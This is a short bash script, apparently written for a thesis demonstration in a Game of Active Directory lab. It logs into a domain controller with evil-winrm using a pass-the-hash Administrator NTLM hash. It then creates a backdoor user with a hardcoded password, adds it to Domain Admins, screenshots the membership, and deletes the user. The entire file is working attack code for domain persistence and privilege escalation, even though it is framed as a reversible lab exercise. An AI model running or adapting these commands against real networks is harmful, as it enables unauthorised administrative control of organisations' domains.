#!/usr/bin/env bash
# Add a backdoor user 'goad_thesis' to the domain, promote to Domain Admins,
# screenshot the membership change, then remove user. Fully reversible.
# Uses ActiveDirectory PS module (works cleanly over WinRM, unlike net.exe
# which silently fails on the password prompt in non-tty WinRM sessions).

evil-winrm -i winterfell.north.sevenkingdoms.local \
  -u Administrator -H dbd13e1c4e338284ac4e9874f7de6ef4 <<'PS_EOF'
Import-Module ActiveDirectory
Write-Host "[*] STEP 1 - BEFORE: current Domain Admins"
Get-ADGroupMember -Identity "Domain Admins" | Select Name, SamAccountName | Format-Table -AutoSize
Write-Host "[*] STEP 2 - CREATE backdoor user 'goad_thesis'"
$pw = ConvertTo-SecureString "P@ssw0rd_committee_demo!" -AsPlainText -Force
New-ADUser -Name "goad_thesis" -SamAccountName "goad_thesis" -AccountPassword $pw -Enabled $true -PassThru | Select Name, SamAccountName, Enabled, DistinguishedName | Format-List
Write-Host "[*] STEP 3 - PROMOTE goad_thesis to Domain Admins"
Add-ADGroupMember -Identity "Domain Admins" -Members "goad_thesis"
Write-Host "[*] STEP 4 - AFTER: Domain Admins now includes goad_thesis"
Get-ADGroupMember -Identity "Domain Admins" | Select Name, SamAccountName | Format-Table -AutoSize
Write-Host "[*] STEP 5 - CLEANUP: remove from group and delete user"
Remove-ADGroupMember -Identity "Domain Admins" -Members "goad_thesis" -Confirm:$false
Remove-ADUser -Identity "goad_thesis" -Confirm:$false
Write-Host "[*] STEP 6 - FINAL: Domain Admins restored to original state"
Get-ADGroupMember -Identity "Domain Admins" | Select Name, SamAccountName | Format-Table -AutoSize
exit
PS_EOF
